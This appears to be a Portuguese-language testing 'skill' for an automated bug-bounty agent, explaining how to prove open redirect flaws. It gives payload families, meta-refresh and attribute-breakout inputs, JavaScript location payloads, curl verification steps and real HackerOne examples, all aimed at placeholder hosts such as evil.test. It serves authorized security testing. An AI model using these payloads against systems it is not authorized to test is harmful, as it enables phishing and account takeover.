---
title: Open Redirect — Payloads base e prova de execução
tags: [redir, open-redirect, payload, location, scheme-relative, prova, diferencial]
upstream: hexbrainai.com class=REDIR (HackerOne #469803, #380939, #1213580, #504751, #288219, #716976)
---

# Open Redirect — payloads base e prova de execução

> Objetivo: provar o redirect com o **menor payload** e um destino único.
> Comece pelo mais simples (`https://SEU-DOMINIO`) e só ofusque quando o alvo
> filtrar. A prova é o `Location` externo, não o `alert`.

## Quando usar

- O parâmetro de destino já foi identificado (`redir-deteccao-e-contexto`).
- Você precisa de uma variante quando o alvo rejeita URL absoluta.
- O sink pode ser header, `<meta>`, JS ou `href` — o payload muda com o contexto.

## 1. Prova mínima

```
https://ALVO/redirect?url=https://SEU-DOMINIO/r93471
```

Confirme:

```bash
curl -sI "https://ALVO/redirect?url=https://SEU-DOMINIO/r93471" \
  | sed -n '1p;/^[Ll]ocation:/p'
# esperado: HTTP/2 302  /  Location: https://SEU-DOMINIO/r93471
```

Regras:

- Um **destino único por parâmetro** (para atribuir qual disparou).
- Um **controle** com destino benigno (`/home`) na mesma requisição.
- O domínio de destino deve ser seu (ou um OAST) — nunca um site de terceiros.

## 2. Famílias de payload base

| Forma | Exemplo | Quando serve |
|---|---|---|
| URL absoluta | `https://evil.test` | caso feliz |
| scheme-relative | `//evil.test` | quando só `http(s)://` é bloqueado |
| path absoluto | `/\/evil.test` (ver skill de bypass) | filtros de "começa com `/`" |
| userinfo | `https://ALVO@evil.test` | validação só do prefixo |
| sufixo | `https://ALVO.evil.test` | validação por `startsWith` |
| relativo + traversal | `/..//evil.test` | normalização (ver skill de path) |

Casos reais desses quatro primeiros: Upserve `/http://stanko.sh/` (#469803),
Starbucks `redirect_url=//www.bughunting.net` (#380939), Affirm `///google.com`
(#1213580), Omise `////bing.com/?...` (#504751).

## 3. Payload por sink

### Header `Location` (3xx)

```
url=https://evil.test
url=//evil.test
```

Prove com `curl -sI`; o `Location` é a evidência.

### `<meta http-equiv=refresh>`

Quando o destino cai num atributo `content` (HTML injection):

```html
<meta http-equiv="refresh" content="0;url=https://evil.test">
```

Se só o valor é refletido dentro de um `<meta>` já existente, quebre o atributo
(ex.: `0;url=https://evil.test" http-equiv="refresh`) — ver
`redir-impacto-e-encadeamento` (quebra de `content`).

### JavaScript

```javascript
location='https://evil.test'
location.href='https://evil.test'
location.replace('https://evil.test')     // sem histórico
top.location.href='https://evil.test'      // dentro de iframe
```

`location.replace` é mais evasivo (sem botão "voltar"); `top.location` funciona
em iframe. Verifique o sink no JS e registre como client-side.

### `href` de link/botão ("voltar/continuar")

```
url=javascript:alert(93471)      → é XSS, não open redirect
url=https://evil.test            → redirect no clique
```

## 4. Provar "redirect" e não "reflexo"

| Situação | Como registrar |
|---|---|
| `30x` + `Location` externo | `confidence: high` (server-side) |
| `<meta>`/JS com destino externo | `medium` (client-side, sem browser) |
| valor refletido no corpo, `Location` fixo | não é achado |
| `Location` relativo/same-origin | não é achado |

## 5. Encadear com o fluxo real

Muitos redirects só disparam **depois de uma ação** (login, logout, salvar,
autorizar OAuth, fechar modal). Reproduza o fluxo inteiro:

- `?logout=<url>` — o redirect ocorre ao deslogar (Expedia #1788006);
- `return_to`/`next` em login — ocorre após autenticar;
- `checkout_url` — após login na loja (Shopify #103772);
- `return_to` em "salvar" — após salvar settings (Moneybird #288219).

O `Location` pode vir em uma resposta **diferente** da que você testou.

## Evidência mínima (`record_finding`)

- `evidence`: status + `Location` literal (ou `<meta>`/JS) com o destino único.
- `control_evidence`: mesma requisição com destino benigno; `Location` fica no alvo.
- `reproduction`: URL/curl exato, incluindo o passo do fluxo (login/logout).
- `impact`: phishing/ATO — sem exagerar; declare se exige clique/login.

## Cobertura (`record_coverage`)

- `payload-base` — absoluto / scheme-relative / path?
- `sink` — header / meta / JS / href?
- `fluxo` — redirect só após login/logout/salvar?
- `controle` — destino benigno no alvo?

## Falsos positivos e kill signals

- `Location` para o próprio host com outro path → não é open redirect.
- Redirect só para allowlist e destino externo rejeitado → tente
  `redir-bypass-allowlist`.
- `javascript:`/`data:` aceito → é XSS (skill de XSS), registre como tal.
- `Location` com o valor **codificado** (`%2F%2F`) que o navegador resolve
  same-origin → confira como o navegador interpreta antes de reportar.

## Orçamento e parada

- Uma prova por parâmetro; não repita o mesmo payload em 20 parâmetros.
- Se 3 formas base falharem, o problema é o filtro → vá para
  `redir-bypass-allowlist`.
- Encerre quando tiver `Location` externo ou a matriz estiver coberta como `safe`.
